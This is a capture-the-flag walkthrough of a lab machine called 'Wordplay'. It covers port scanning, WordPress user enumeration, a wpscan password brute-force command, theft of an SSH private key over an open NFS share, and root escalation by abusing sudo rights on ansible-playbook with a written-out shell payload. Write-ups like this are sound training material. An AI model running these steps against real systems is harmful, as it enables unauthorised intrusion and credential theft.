# Wordplay

*lab link:* https://www.hacksmarter.org/courses/e26e8323-1a48-414f-8342-ecea9be70d84/

---

### Port enumeration 
```bash
rustscan -a 10.0.31.89 -g -- -Pn                                                                                                              
10.0.31.89 -> [22,80,111,2049,37283,40649,41119,46037,51121]
```

```bash
 sudo nmap -sTCV -Pn -open -T4 10.0.31.89 -p 22,80,111,2049,37283,40649,41119,46037,51121                                                                 
[sudo] password for kali: 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-19 15:17 -0500
Nmap scan report for 10.0.31.89
Host is up (0.030s latency).

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 10.2p1 Ubuntu 2ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http     Apache httpd 2.4.66 ((Ubuntu))
|_http-server-header: Apache/2.4.66 (Ubuntu)
|_http-generator: WordPress 6.9.4
|_http-title: The Wired
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      36125/udp   mountd
|   100005  1,2,3      50746/udp6  mountd
|   100005  1,2,3      51121/tcp   mountd
|   100005  1,2,3      58371/tcp6  mountd
|   100021  1,3,4      40748/udp6  nlockmgr
|   100021  1,3,4      44445/tcp6  nlockmgr
|   100021  1,3,4      46037/tcp   nlockmgr
|   100021  1,3,4      54323/udp   nlockmgr
|   100024  1          37283/tcp   status
|   100024  1          38815/tcp6  status
|   100024  1          53070/udp6  status
|   100024  1          58542/udp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
2049/tcp  open  nfs_acl  3 (RPC #100227)
37283/tcp open  status   1 (RPC #100024)
40649/tcp open  mountd   1-3 (RPC #100005)
41119/tcp open  mountd   1-3 (RPC #100005)
46037/tcp open  nlockmgr 1-4 (RPC #100021)
51121/tcp open  mountd   1-3 (RPC #100005)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```


---
### path enumeration

I didn't find any interesting paths using `feroxbuster` other than those pointing to WordPress CMS.
```bash
feroxbuster --url http://lklinux1.local -w ~/tools/wordlist/big2_Gh0s1h.txt -A -C 404
```

![[Pasted image 20261223220226.png]]

---
### WordPress enumeration

Since we found out that the web service is using WordPress, we can us `wpsan` in order to findout used plugins (`vp`) and  themes (`vt`) and there versions and also we can enumerate users (`u1-u10`)
```bash
wpscan --url http://lklinux1.local --random-user-agent --api-token <token> -e vp,vt,u1-10
```

At first we can notice many vulnerable plugins whith could lead to an unauthenticated LFI or RCE.
![[Pasted image 20261221195650.png]]


But then 2 users were found.
![[Pasted image 20261221200724.png]]
##### Manual default credentials testing
The login page was too slow and crashing at every request. So instead, I grabbed the request with `Caido` And tried some default passwords with our 2 found users and, We got a hit with `john:john`.
![[Pasted image 20261221201658.png]]
##### Brute-force attack

We can perform a brute-force attack on the user "admin" with `wpscan` also
```bash
wpscan --url http://lklinux1.local --random-user-agent -U admin -P /usr/share/wordlists/rockyou.txt 
```

The advancement was very slow and no password was found.
![[Pasted image 20261224003858.png]]

##### quitting WordPress
Since the web service was very slow and keep getting timeout even after finding a valid set of credential, I decided to move to other paths.

---
### NFS Attack

NFS  with `nlockmgr` and `mountd` could indicate an unauthenticated remote folder access.

so lets found out which folder is available to be exported:
```bash
showmount -e 10.0.31.89
```

And we have one:
![[Pasted image 20261223224537.png]]

We mount it to a local folder.
![[Pasted image 20261223223935.png]]

Unfortunately, we can find only 2 PDF files with nothing worth using next.

##### NetExec

`netexec` is capable of interacting with NFS protocol. 
We notice that we have a read/write actions on the machine.
![[Pasted image 20261223232154.png]]

After some enumeration (with `--ls`), we are able to get (with `--get-file`)"martin" local machine user SSH private key from his home folder.
![[Pasted image 20261221205453.png]]

And we have access as "martin" to the machine.
![[Pasted image 20261224145308.png]]
![[Pasted image 20261221205635.png]]

---
### Machine enumeration and compromising

No other interactive user, beside root, on the machine.
![[Pasted image 20261221205826.png]]
##### MySQL
We find out an open MySQL port on localhost. 
![[Pasted image 20261221211006.png]]

after port forwarding to my attack machine , using `Ligolo`, I used some `nmap` NSE to enumerate it further and where we detect potential valid SQL credential.
![[Pasted image 20261221214423.png]]

Then I tried them locally on the remote machine but access is denied for all of them.
![[Pasted image 20261221215354.png]]

##### PrivEsc 

with `sudo -l` we can execute as "root" the following bin:
![[Pasted image 20261221215601.png]]

serching on https://gtfobins.org/, we can find a technique to abuse it.![[Pasted image 20261221220314.png]]

After tweaking it a bit to open `/root/root.txt` access to every one, we are able to confirm that the machine can be rooted using this path. No need for much cleanup next.
```bash
$ echo '[{hosts: localhost, tasks: [shell: /bin/bash chmod 777 /root/root.txt]}]' >/tmp/privesc
$s sudo -u root /usr/bin/ansible-playbook /tmp/privesc
```

![[Pasted image 20261223235952.png]]

--- 
Happy hunting!
